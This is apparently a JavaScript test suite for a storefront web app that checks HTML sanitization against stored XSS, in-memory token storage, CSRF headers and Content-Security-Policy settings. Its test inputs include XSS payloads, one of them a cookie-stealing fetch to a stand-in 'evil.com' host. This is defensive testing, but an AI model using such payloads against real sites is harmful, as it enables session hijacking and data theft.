// web-app/tests/storedXssAndSessionSecurity.test.mjs
import { describe, it, before } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import zlib from 'node:zlib';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const rootDir = path.resolve(__dirname, '../..');
const webAppDir = path.resolve(__dirname, '..');

import worker_threads from 'node:worker_threads';

// Node 20 / undici compatibility shim for environments lacking native zstd decompression in node:zlib
if (!zlib.createZstdDecompress) {
    zlib.createZstdDecompress = function() {};
}
if (zlib.constants && !zlib.constants.ZSTD_d_windowLogMax) {
    zlib.constants.ZSTD_d_windowLogMax = 23;
}
if (typeof worker_threads.markAsUncloneable !== 'function') {
    worker_threads.markAsUncloneable = function(obj) { return obj; };
}
if (typeof globalThis.Iterator === 'undefined') {
    globalThis.Iterator = class Iterator {
        [Symbol.iterator]() { return this; }
    };
}
if (!globalThis.Iterator.prototype.find) {
    globalThis.Iterator.prototype.find = function(predicate) {
        for (const item of this) {
            if (predicate(item)) return item;
        }
        return undefined;
    };
}
if (!Promise.withResolvers) {
    Promise.withResolvers = function() {
        let resolve, reject;
        const promise = new Promise((res, rej) => {
            resolve = res;
            reject = rej;
        });
        return { promise, resolve, reject };
    };
}

const { JSDOM } = await import('jsdom');

// Bootstrap JSDOM environment so DOMPurify can run in Node test runner
const dom = new JSDOM('<!DOCTYPE html><html><body></body></html>', {
    url: 'https://cartyshop.store'
});
globalThis.window = dom.window;
globalThis.document = dom.window.document;
globalThis.HTMLElement = dom.window.HTMLElement;
globalThis.sessionStorage = dom.window.sessionStorage;
globalThis.localStorage = dom.window.localStorage;

describe('Stored Cross-Site Scripting (XSS) & Ingestion Remediation', () => {
    let sanitizeHtml;
    let stripHtml;
    let SafeHtml;
    let React;
    let renderToStaticMarkup;

    before(async () => {
        const sanitizer = await import('../src/lib/sanitizeHtml.ts');
        sanitizeHtml = sanitizer.sanitizeHtml;
        stripHtml = sanitizer.stripHtml;
        SafeHtml = (await import('../src/components/common/SafeHtml.tsx')).SafeHtml;

        React = (await import('react')).default;
        renderToStaticMarkup = (await import('react-dom/server')).renderToStaticMarkup;
    });

    describe('Script and Execution Tag Stripping', () => {
        it('strips basic inline <script> tags and embedded executable code', () => {
            const payload = '<p>Normal text</p><script>alert("XSS")</script>';
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('<script>'), false);
            assert.strictEqual(sanitized.includes('alert("XSS")'), false);
            assert.match(sanitized, /<p>Normal text<\/p>/);
        });

        it('neutralizes obfuscated and nested script tags', () => {
            const payload = '<div><script><script>alert("nested")</script></script>Safe Product</div>';
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('<script'), false);
            assert.strictEqual(sanitized.includes('alert("nested")'), false);
            assert.match(sanitized, /Safe Product/);
        });

        it('strips iframes, objects, embeds, and applets', () => {
            const payload = `
                <div>
                    <iframe src="javascript:alert(1)"></iframe>
                    <object data="evil.swf"></object>
                    <embed src="evil.pdf"></embed>
                    <p>Protected Product Description</p>
                </div>
            `;
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('<iframe'), false);
            assert.strictEqual(sanitized.includes('<object'), false);
            assert.strictEqual(sanitized.includes('<embed'), false);
            assert.match(sanitized, /Protected Product Description/);
        });

        it('strips SVG and MathML execution vectors', () => {
            const svgPayload = '<svg onload="alert(document.cookie)"><circle r="10"/></svg>';
            const mathPayload = '<math><mi xlink:href="javascript:alert(1)">click</mi></math>';

            assert.strictEqual(sanitizeHtml(svgPayload).includes('<svg'), false);
            assert.strictEqual(sanitizeHtml(svgPayload).includes('onload'), false);
            assert.strictEqual(sanitizeHtml(mathPayload).includes('<math'), false);
            assert.strictEqual(sanitizeHtml(mathPayload).includes('javascript:'), false);
        });
    });

    describe('Inline Event Handler Elimination', () => {
        it('strips onerror handlers on img elements', () => {
            const payload = '<img src="https://example.com/fake.jpg" onerror="alert(localStorage.getItem(\'shophub_auth_token\'))" alt="Item">';
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('onerror'), false);
            assert.strictEqual(sanitized.includes('localStorage'), false);
        });

        it('strips onclick, onmouseover, onload, and onfocus attributes across all tags', () => {
            const payload = `
                <div onmouseover="alert('hover')">
                    <p onclick="alert('click')">Clickable text</p>
                    <span onfocus="alert('focus')">Focus</span>
                    <strong onload="alert('load')">Bold</strong>
                </div>
            `;
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('onmouseover'), false);
            assert.strictEqual(sanitized.includes('onclick'), false);
            assert.strictEqual(sanitized.includes('onfocus'), false);
            assert.strictEqual(sanitized.includes('onload'), false);
            assert.match(sanitized, /Clickable text/);
            assert.match(sanitized, /<strong>Bold<\/strong>/);
        });

        it('neutralizes unclosed tags with event handlers', () => {
            const payload = '<img src=x onerror=alert(1)';
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('onerror'), false);
            assert.strictEqual(sanitized.includes('alert(1)'), false);
        });
    });

    describe('Dangerous URL Scheme Filtering', () => {
        it('removes javascript: protocol in anchor tags', () => {
            const payload = '<a href="javascript:alert(document.cookie)">Malicious Link</a>';
            const sanitized = sanitizeHtml(payload);

            assert.strictEqual(sanitized.includes('javascript:'), false);
            assert.strictEqual(sanitized.includes('href="javascript'), false);
        });

        it('neutralizes decimal and hexadecimal entity-encoded javascript schemes', () => {
            const hexPayload = '<a href="&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;alert(1)">Hex JS</a>';
            const decPayload = '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(2)">Dec JS</a>';

            assert.strictEqual(sanitizeHtml(hexPayload).includes('href'), false);
            assert.strictEqual(sanitizeHtml(decPayload).includes('href'), false);
        });

        it('blocks data: text/html and vbscript: protocols', () => {
            const dataPayload = '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Data URI</a>';
            const vbPayload = '<a href="vbscript:msgbox(1)">VBScript</a>';

            assert.strictEqual(sanitizeHtml(dataPayload).includes('data:text/html'), false);
            assert.strictEqual(sanitizeHtml(vbPayload).includes('vbscript:'), false);
        });

        it('permits safe https links and automatically appends rel="noopener noreferrer" to target="_blank"', () => {
            const payload = '<a href="https://trustedsite.com/spec.pdf" target="_blank">User Manual</a>';
            const sanitized = sanitizeHtml(payload);

            assert.match(sanitized, /href="https:\/\/trustedsite\.com\/spec\.pdf"/);
            assert.match(sanitized, /rel="noopener noreferrer"/);
        });

        it('neutralizes protocol-relative URLs to prevent unvetted external redirects', () => {
            const protoPayload1 = '<a href="//attacker.com">Phishing 1</a>';
            const protoPayload2 = '<a href="/\\attacker.com">Phishing 2</a>';
            const protoPayload3 = '<a href="\\\\attacker.com">Phishing 3</a>';

            assert.strictEqual(sanitizeHtml(protoPayload1).includes('href'), false);
            assert.strictEqual(sanitizeHtml(protoPayload2).includes('href'), false);
            assert.strictEqual(sanitizeHtml(protoPayload3).includes('href'), false);
        });

        it('neutralizes whitespace and control-character obfuscated javascript schemes', () => {
            const spacePayload = '<a href=" \t javascript:alert(1)">Space JS</a>';
            const colonPayload = '<a href="javascript&#x3a;alert(1)">Colon JS</a>';

            assert.strictEqual(sanitizeHtml(spacePayload).includes('href'), false);
            assert.strictEqual(sanitizeHtml(colonPayload).includes('href'), false);
        });

        it('handles title attributes containing target="_blank" without attribute mangling', () => {
            const payload = '<a title=\'target="_blank"\' href="https://legit.com">Legit Link</a>';
            const sanitized = sanitizeHtml(payload);

            assert.match(sanitized, /href="https:\/\/legit\.com"/);
            assert.match(sanitized, /title="target=&quot;_blank&quot;"/);
        });
    });

    describe('Preservation of Legitimate Product Formatting', () => {
        it('preserves headings, paragraphs, bold, italics, underline, and blockquotes', () => {
            const legitimateHtml = `
                <h1>Premium Wireless Headphones</h1>
                <p>Engineered with <strong>high-fidelity audio</strong> and <em>active noise cancellation</em>.</p>
                <blockquote>"The clearest soundstage in its class."</blockquote>
                <p>Features <u>ergonomic comfort</u> and <s>bulkiness</s> sleek minimalism.</p>
            `;
            const sanitized = sanitizeHtml(legitimateHtml);

            assert.match(sanitized, /<h1>Premium Wireless Headphones<\/h1>/);
            assert.match(sanitized, /<strong>high-fidelity audio<\/strong>/);
            assert.match(sanitized, /<em>active noise cancellation<\/em>/);
            assert.match(sanitized, /<blockquote>"The clearest soundstage in its class\."<\/blockquote>/);
            assert.match(sanitized, /<u>ergonomic comfort<\/u>/);
            assert.match(sanitized, /<s>bulkiness<\/s>/);
        });

        it('preserves bulleted and numbered lists', () => {
            const listHtml = `
                <ul>
                    <li>Bluetooth 5.3 multi-point pairing</li>
                    <li>40-hour battery life with fast charge</li>
                </ul>
                <ol>
                    <li>Power on headset</li>
                    <li>Connect via Settings</li>
                </ol>
            `;
            const sanitized = sanitizeHtml(listHtml);

            assert.match(sanitized, /<ul>\s*<li>Bluetooth 5\.3 multi-point pairing<\/li>/);
            assert.match(sanitized, /<ol>\s*<li>Power on headset<\/li>/);
        });

        it('preserves specification tables with thead, tbody, tr, th, and td', () => {
            const tableHtml = `
                <table>
                    <thead>
                        <tr><th>Dimension</th><th>Measurement</th></tr>
                    </thead>
                    <tbody>
                        <tr><td>Weight</td><td>250g</td></tr>
                        <tr><td>Driver Size</td><td>40mm</td></tr>
                    </tbody>
                </table>
            `;
            const sanitized = sanitizeHtml(tableHtml);

            assert.match(sanitized, /<table>/);
            assert.match(sanitized, /<thead>/);
            assert.match(sanitized, /<th>Dimension<\/th>/);
            assert.match(sanitized, /<td>250g<\/td>/);
        });
    });

    describe('Plain-Text Extraction (stripHtml)', () => {
        it('removes all markup tags and normalizes whitespace for snippets and chat cards', () => {
            const html = '<h2>Specifications</h2><p>Includes <strong>fast charger</strong> and travel case.</p>';
            const plain = stripHtml(html);

            assert.strictEqual(plain, 'Specifications Includes fast charger and travel case.');
            assert.strictEqual(plain.includes('<'), false);
            assert.strictEqual(plain.includes('>'), false);
        });
    });

    describe('Real React Component Rendering (SafeHtml)', () => {
        it('renders legitimate rich text safely into DOM markup', () => {
            const markup = renderToStaticMarkup(
                React.createElement(SafeHtml, {
                    html: '<p>Pure <strong>cotton</strong> t-shirt.</p>',
                    className: 'prose'
                })
            );

            assert.match(markup, /<div class="prose"><p>Pure <strong>cotton<\/strong> t-shirt\.<\/p><\/div>/);
        });

        it('renders nothing when provided empty, null, or script-only content', () => {
            const nullMarkup = renderToStaticMarkup(React.createElement(SafeHtml, { html: null }));
            assert.strictEqual(nullMarkup, '');

            const scriptMarkup = renderToStaticMarkup(React.createElement(SafeHtml, { html: '<script>alert(1)</script>' }));
            assert.strictEqual(scriptMarkup, '');
        });

        it('strips malicious payloads when rendered as a React component', () => {
            const maliciousMarkup = renderToStaticMarkup(
                React.createElement(SafeHtml, {
                    html: '<p>Legit</p><img src=x onerror="fetch(\'https://evil.com?c=\'+document.cookie)"><script>alert(1)</script>'
                })
            );

            assert.strictEqual(maliciousMarkup.includes('onerror'), false);
            assert.strictEqual(maliciousMarkup.includes('evil.com'), false);
            assert.strictEqual(maliciousMarkup.includes('<script>'), false);
            assert.match(maliciousMarkup, /<p>Legit<\/p>/);
        });
    });
});

describe('Authentication Token Lifecycle & Session Storage Hardening', () => {
    let TokenManager;
    let apiClient;
    let apiService;
    let authService;

    before(async () => {
        // Clear any storage
        globalThis.localStorage.clear();
        globalThis.sessionStorage.clear();

        const tokenManagerModule = await import('../src/services/TokenManager.ts');
        TokenManager = tokenManagerModule.TokenManager;

        const apiServiceModule = await import('../src/api/apiService.ts');
        apiClient = apiServiceModule.apiClient;
        apiService = apiServiceModule.apiService;

        const authServiceModule = await import('../src/api/authService.ts');
        authService = authServiceModule.authService;
    });

    it('TokenManager does NOT persist JWT credentials into localStorage (prevents DOM XSS extraction)', async () => {
        const dummyJwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoxMjN9.dummy_signature';

        await TokenManager.setToken(dummyJwt);

        // Verify token is held in-memory
        const retrievedToken = await TokenManager.getAccessToken();
        assert.strictEqual(retrievedToken, dummyJwt);

        // CRITICAL SECURITY INVARIANT: localStorage MUST NOT contain the token
        assert.strictEqual(
            globalThis.localStorage.getItem('shophub_auth_token'),
            null,
            'Security Invariant: Raw JWT must NEVER reside in localStorage'
        );

        // Persistent non-sensitive login hint (allows session rehydration in new tabs)
        assert.strictEqual(globalThis.localStorage.getItem('carty_logged_in'), 'true');
        assert.strictEqual(TokenManager.hasValidToken(), true);
    });

    it('session rehydration hint persists across simulated new browser tabs while keeping zero secrets in storage', async () => {
        // Simulate a new browser tab: memory closure is reset to null
        await TokenManager.clearToken();
        globalThis.localStorage.setItem('carty_logged_in', 'true');

        // Verify memory token is null (relying on HttpOnly cookie)
        assert.strictEqual(await TokenManager.getAccessToken(), null);

        // Verify hasValidToken returns true so app attempts session restoration via GET /me
        assert.strictEqual(TokenManager.hasValidToken(), true);

        // Verify localStorage contains ZERO sensitive tokens
        assert.strictEqual(globalThis.localStorage.getItem('shophub_auth_token'), null);
    });

    it('persistent login hint alone is never treated as proof of authentication', async () => {
        globalThis.localStorage.clear();
        // Attacker or stale state sets the login hint; the server refuses the session
        globalThis.localStorage.setItem('carty_logged_in', 'true');
        assert.strictEqual(TokenManager.hasValidToken(), true);

        const origGet = apiService.get;
        apiService.get = async () => ({ success: false });
        try {
            assert.strictEqual(await authService.getCurrentUser(), null, 'A tampered hint with no valid session must give no user');
        } finally {
            apiService.get = origGet;
        }
        assert.strictEqual(globalThis.localStorage.getItem('carty_logged_in'), null, 'The refused hint is cleared');
        assert.strictEqual(globalThis.localStorage.getItem('shophub_current_user'), null);
        assert.strictEqual(globalThis.sessionStorage.getItem('shophub_current_user'), null);
    });

    it('the user profile is never stored in the browser, and one an earlier version left is erased', async () => {
        await TokenManager.setToken('session-token');
        // Left by an earlier version, in either storage (or planted)
        globalThis.localStorage.setItem('shophub_current_user', JSON.stringify({ id: '123', email: 'user@example.com', role: 'admin' }));
        globalThis.sessionStorage.setItem('shophub_current_user', JSON.stringify({ id: '123', email: 'user@example.com', role: 'admin' }));

        const origGet = apiService.get;
        apiService.get = async () => ({ success: true, data: { id: 7, email_address: 'real@example.com', name: 'Real', role: 'customer' } });
        try {
            const result = await authService.getCurrentUser();
            assert.strictEqual(result.user.email, 'real@example.com', 'The user comes from the server, not from storage');
            assert.strictEqual(result.user.role, 'customer');
        } finally {
            apiService.get = origGet;
        }
        assert.strictEqual(globalThis.localStorage.getItem('shophub_current_user'), null);
        assert.strictEqual(globalThis.sessionStorage.getItem('shophub_current_user'), null);
        assert.ok(!JSON.stringify({ ...globalThis.localStorage }).includes('real@example.com'), 'No profile data in localStorage');
        assert.ok(!JSON.stringify({ ...globalThis.sessionStorage }).includes('real@example.com'), 'No profile data in sessionStorage');
        globalThis.localStorage.clear();
    });

    it('clearToken wipes in-memory credentials and purges session flags', async () => {
        await TokenManager.clearToken();

        assert.strictEqual(await TokenManager.getAccessToken(), null);
        assert.strictEqual(TokenManager.hasValidToken(), false);
        assert.strictEqual(globalThis.localStorage.getItem('carty_logged_in'), null);
        assert.strictEqual(globalThis.localStorage.getItem('shophub_auth_token'), null);
    });

    it('apiClient is configured with withCredentials=true and X-Requested-With for CSRF immunity', () => {
        assert.strictEqual(
            apiClient.defaults.withCredentials,
            true,
            'apiClient must have withCredentials=true to exchange HttpOnly cookies with backend'
        );

        assert.strictEqual(
            apiClient.defaults.headers['X-Requested-With'],
            'XMLHttpRequest',
            'apiClient must send X-Requested-With header to satisfy backend CSRF checks'
        );
    });
});

describe('Frontend Rich-Text Sinks Regression Audit', () => {
    it('ProductDetail.tsx uses SafeHtml instead of raw dangerouslySetInnerHTML for descriptions', () => {
        const productDetailPath = path.join(webAppDir, 'src/pages/ProductDetail.tsx');
        const content = fs.readFileSync(productDetailPath, 'utf8');

        assert.match(content, /import\s+\{\s*SafeHtml\s*\}\s+from\s+['"]\.\.\/components\/common\/SafeHtml['"]/);
        assert.match(content, /<SafeHtml\s+html=\{product\.description\}/);
        assert.doesNotMatch(content, /dangerouslySetInnerHTML=\{\{\s*__html:\s*product\.description\s*\}\}/);
    });

    it('the product form (ProductViewModal) uses SafeHtml in draft description preview mode', () => {
        const modalPath = path.join(webAppDir, 'src/components/products/productModal/DetailsTab.tsx');
        const content = fs.readFileSync(modalPath, 'utf8');

        assert.match(content, /import\s+\{\s*SafeHtml\s*\}\s+from\s+["']\.\.\/\.\.\/common\/SafeHtml["']/);
        assert.match(content, /<SafeHtml\s+html=\{draft\.description\}/);
    });

    it('ChatProductCard.tsx uses stripHtml to display sanitized plain-text snippets', () => {
        const chatCardPath = path.join(webAppDir, 'src/components/chat/ChatProductCard.tsx');
        const content = fs.readFileSync(chatCardPath, 'utf8');

        assert.match(content, /import\s+\{\s*stripHtml\s*\}\s+from\s+['"]\.\.\/\.\.\/lib\/sanitizeHtml['"]/);
        assert.match(content, /\{stripHtml\(product\.description\)\}/);
    });

    it('nginx.server.conf enforces authoritative security headers (HSTS, nosniff, frame options)', () => {
        const nginxConfPath = path.join(rootDir, 'nginx.server.conf');
        const content = fs.readFileSync(nginxConfPath, 'utf8');

        assert.match(content, /add_header\s+X-Frame-Options\s+"SAMEORIGIN"/);
        assert.match(content, /add_header\s+X-Content-Type-Options\s+"nosniff"/);
        assert.match(content, /add_header\s+Strict-Transport-Security/);
        // The CSP comes from the storefront server with a per-request nonce. A second policy from
        // nginx would also be enforced and block the page's inline hydration scripts.
        assert.doesNotMatch(content, /add_header\s+Content-Security-Policy/);
    });

    it('the storefront server sends the Content-Security-Policy with a per-request nonce', () => {
        const entry = fs.readFileSync(path.join(webAppDir, 'src/entry.server.tsx'), 'utf8');

        assert.match(entry, /randomBytes\(16\)/);
        assert.match(entry, /responseHeaders\.set\('Content-Security-Policy', contentSecurityPolicy\(nonce, SENTRY_DSN\)\)/);
        assert.match(entry, /<ServerRouter[^>]*nonce=\{nonce\}/);
        assert.match(entry, /renderToPipeableStream\([\s\S]*\{\s*nonce,/);
    });

    it('Content-Security-Policy allows nonce scripts and Razorpay checkout, and nothing broader', async () => {
        const { contentSecurityPolicy } = await import('../src/lib/csp.ts');
        const policy = contentSecurityPolicy('abc123');
        const directive = (name) => policy.split('; ').find((d) => d.startsWith(`${name} `))?.split(' ').slice(1);

        const scriptSrc = directive('script-src');
        assert.ok(scriptSrc.includes("'nonce-abc123'"), 'script-src must carry the request nonce');
        assert.ok(scriptSrc.includes('https://checkout.razorpay.com'), 'CSP must allow checkout.razorpay.com script');
        assert.ok(!scriptSrc.includes("'unsafe-inline'"), 'inline scripts must need the nonce');
        assert.ok(directive('frame-src').includes('https://api.razorpay.com'), 'CSP must allow the Razorpay frame');
        assert.ok(directive('img-src').includes('https:'), 'CSP must allow product and Razorpay images over HTTPS');
        assert.deepStrictEqual(directive('frame-ancestors'), ["'self'"]);
        assert.deepStrictEqual(directive('object-src'), ["'none'"]);

        // Regression: connect-src must be tightly scoped and NOT include arbitrary https:
        assert.deepStrictEqual(directive('connect-src'), ["'self'", 'https://lumberjack.razorpay.com', 'https://api.razorpay.com']);
    });

    it('with error reporting on, browsers may also connect to the DSN host, and only that host', async () => {
        const { contentSecurityPolicy } = await import('../src/lib/csp.ts');
        const connectSrc = (dsn) => contentSecurityPolicy('n', dsn).split('; ').find((d) => d.startsWith('connect-src '));

        assert.match(connectSrc('https://abc@o123.ingest.sentry.io/456'), / https:\/\/o123\.ingest\.sentry\.io$/);
        assert.match(connectSrc('https://abc@errors.example.com/1'), / https:\/\/errors\.example\.com$/);
        assert.match(connectSrc('not a url'), / https:\/\/api\.razorpay\.com$/);
    });
});
